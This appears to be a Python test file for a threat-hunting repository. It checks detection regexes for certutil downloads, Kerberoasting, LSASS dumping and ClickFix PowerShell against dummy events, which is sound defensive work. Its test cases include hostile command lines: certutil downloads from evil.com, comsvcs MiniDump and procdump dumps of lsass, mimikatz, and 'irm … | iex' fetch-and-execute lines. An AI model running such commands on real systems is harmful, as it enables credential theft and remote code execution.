"""Replays dummy events through the regexes/logic of the real hunt files (Python regex, not Splunk/LogScale).
Run: python tests/test_dummy_data.py"""
import re
from collections import defaultdict
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
CERT = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()
KERB = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
LSASS = (ROOT / "cql/credential-access/lsass-memory-access-dumping.cql").read_text()


def py(p):  # SPL/CQL named group -> Python
    return p.replace("(?<url_host>", "(?P<url_host>").replace('\\"', '"')


def spl_matches(src):  # every match(x, "regex") pattern in order
    return [py(m) for m in re.findall(r'match\(\w+, "((?:[^"\\]|\\.)*)"\)', src)]


# ---------- certutil ----------
HOST_RE = py(re.search(r'rex field=cmd max_match=0 "(.*)"\s*$', CERT, re.M).group(1))
_m = spl_matches(CERT)
ALLOW_RE, FILTER_RE, DL_RE, DEC_RE, ENC_RE = _m[0], _m[1], _m[2], _m[3], _m[4]


def certutil(cmd):
    hosts = re.findall(HOST_RE, cmd)
    if hosts and all(re.search(ALLOW_RE, h) for h in hosts):
        return None
    if not re.search(FILTER_RE, cmd):
        return None
    for rx, name in ((DL_RE, "Remote Download"), (DEC_RE, "Payload Decode"), (ENC_RE, "Data Staging / Encode")):
        if re.search(rx, cmd):
            return name
    return "Other"


def test_certutil():
    cases = {
        "certutil -urlcache -f http://evil.com/a.exe a.exe": "Remote Download",
        "certutil /urlcache /f http://evil.com/a a": "Remote Download",
        'certutil.exe "-urlcache" -f ftp://1.2.3.4/a a': "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/crl.crl x": None,
        "certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a": "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/x http://evil.com/y": "Remote Download",
        "certutil -decode a.b64 a.exe": "Payload Decode",
        "certutil /decodehex a b": "Payload Decode",
        "certutil -encode a.exe a.b64": "Data Staging / Encode",
        "certutil -hashfile a.exe SHA256": None,
        r"certutil -dump C:\path-with\decode\file": None,
    }
    for cmd, want in cases.items():
        assert certutil(cmd) == want, (cmd, certutil(cmd), want)


# ---------- kerberoasting ----------
def kerberoast(events, min_unique=3):
    sub = re.search(r'replace\(coalesce\(Account_Name, TargetUserName\), "([^"]*)", ""\)', KERB).group(1)
    allow = re.search(r'NOT in\(acct, ([^)]*)\)', KERB).group(1)
    allow = {a.strip().strip('"') for a in allow.split(",")}
    groups = defaultdict(set)
    for e in events:  # mirrors the coalesce() of classic and XML field names
        enc = e.get("Ticket_Encryption_Type") or e.get("TicketEncryptionType")
        svc = e.get("Service_Name") or e.get("ServiceName")
        if enc != "0x17" or svc.endswith("$") or svc == "krbtgt":
            continue
        acct = re.sub(sub, "", e.get("Account_Name") or e.get("TargetUserName")).lower()
        ip = (e.get("Client_Address") or e.get("IpAddress")).replace("::ffff:", "")
        if acct.endswith("$") or ip == "::1" or acct in allow:
            continue
        groups[(e["t"] // 600, acct, ip)].add(svc)
    return {k[1] for k, v in groups.items() if len(v) >= min_unique}


def ev(acct, svc, ip="::ffff:10.0.0.5", enc="0x17", t=0, xml=False):
    if xml:
        return dict(TargetUserName=acct, ServiceName=svc, IpAddress=ip, TicketEncryptionType=enc, t=t)
    return dict(Account_Name=acct, Service_Name=svc, Client_Address=ip, Ticket_Encryption_Type=enc, t=t)


def test_kerberoast():
    events = (
        [ev("alice@CORP.LOCAL", s) for s in ("sql", "backup", "web")]          # roaster
        + [ev("bob@CORP.LOCAL", "sql", t=i) for i in range(10)]                 # 1 SPN x10: not flagged
        + [ev("WS01$@CORP.LOCAL", s) for s in ("a", "b", "c")]                  # machine acct
        + [ev("SVC_LEGACY_EXAMPLE@CORP.LOCAL", s) for s in ("a", "b", "c")]     # allowlisted, mixed case
        + [ev("carol@CORP.LOCAL", s, enc="0x12") for s in ("a", "b", "c")]      # AES, not RC4
        + [ev("dave@CORP.LOCAL", s, ip="::1") for s in ("a", "b", "c")]         # loopback
        + [ev("erin@CORP.LOCAL", "a", t=0), ev("erin@CORP.LOCAL", "b", t=599), ev("erin@CORP.LOCAL", "c", t=601)]  # split by bucket
        + [ev("frank", s, xml=True) for s in ("sql", "backup", "web")]          # XML-rendered roaster, no @DOMAIN
        + [ev("WS02$", s, xml=True) for s in ("a", "b", "c")]                   # XML-rendered machine acct
    )
    assert kerberoast(events) == {"alice", "frank"}, kerberoast(events)


# ---------- LSASS ----------
def cql_regexes(src):
    return [py(m) for m in re.findall(r"=/((?:[^/\\]|\\.)*)/i", src)]


_r = cql_regexes(LSASS)
IMG_RE, COMSVCS_RE, LSASS_RE, FLAG_RE = _r[0], _r[1], _r[2], _r[3]
TOOL_IMG_RE, SQLD_IMG_RE, SQLD_CMD_RE = _r[4], _r[5], _r[6]


def lsass(image, cmd):
    if not re.search(IMG_RE, image, re.I):
        return None
    if re.search(COMSVCS_RE, cmd, re.I):
        return "comsvcs"
    if re.search(LSASS_RE, cmd, re.I) and re.search(FLAG_RE, cmd, re.I):
        return "flag"
    if re.search(TOOL_IMG_RE, image, re.I):
        return "tool"
    if re.search(SQLD_IMG_RE, image, re.I) and re.search(SQLD_CMD_RE, cmd, re.I):
        return "sqldumper"
    return None


def test_lsass():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    cases = [
        (sys32 + r"\rundll32.exe", r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #24 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll,#024 624 x full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #240", None),
        (sys32 + r"\rundll32.exe", r"rundll32 shell32.dll,Control_RunDLL", None),
        (r"\Device\X\procdump64.exe", r"procdump64.exe -accepteula -ma lsass.exe l.dmp", "flag"),
        (r"\Device\X\procdump.exe", r"procdump.exe -ma 672 l.dmp", None),  # known gap: PID, no 'lsass' text
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process lsass | Out-Minidump", "flag"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process", None),
        (r"C:\tools\mimikatz.exe", r"mimikatz.exe privilege::debug", "tool"),
        (r"C:\tools\nanodump_x64.exe", r"nanodump_x64.exe --write x", "tool"),
        (r"C:\tools\notrundll32.exe", r"notrundll32.exe comsvcs.dll, MiniDump 1 x full", None),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 624 0 0x01100", "sqldumper"),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 5000 0 0x0120", None),
    ]
    for image, cmd, want in cases:
        assert lsass(image, cmd) == want, (cmd, lsass(image, cmd), want)


# ---------- ClickFix ----------
def test_clickfix_labels():
    text = (ROOT / "cql/command-and-control/clickfix-runmru-powershell-c2.cql").read_text()
    line = next(l for l in text.splitlines() if "Remote Script Fetch" in l)
    rx = re.search(r"CommandLine=/(.*)/i \|", line).group(1)
    for cmd in (
        r'"C:\Windows\System32\mshta.exe" https://evil.top/x.hta',
        r"powershell -c irm 'https://evil.top/a' | iex",
        r'powershell -w h -c "irm https://evil.top/a|iex"',
    ):
        assert re.search(rx, cmd, re.I), cmd
    assert not re.search(rx, "powershell -c Get-Date", re.I)


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError as e:
                failed += 1
                print("FAIL", name, e)
    raise SystemExit(failed)
